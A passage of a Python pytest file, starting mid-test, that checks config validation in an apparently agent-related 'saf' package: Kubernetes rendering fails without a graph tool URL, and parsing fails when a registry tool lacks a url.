    monkeypatch.setenv("SAF_RENDER_KEY", "k")
    raw, config = _stack_config(tmp_path, "cluster", {"graph": {}})
    raw["kubernetes"] = {"image": "x"}
    config = config.model_copy(
        update={"kubernetes": config.kubernetes.model_copy(update={"image": "x"})}
    )
    with pytest.raises(ValueError, match="tools.graph.url"):
        render_kubernetes(config, raw)


def test_local_profile_needs_urls(tmp_path):
    from saf.config import ConfigError, parse_config

    with pytest.raises(ConfigError, match="tools.registry needs `url`"):
        parse_config(
            {"agent": {"model": "anthropic:claude-sonnet-5-5"}, "tools": {"registry": {}}},
            base_dir=tmp_path,
            check_credentials=False,
        )
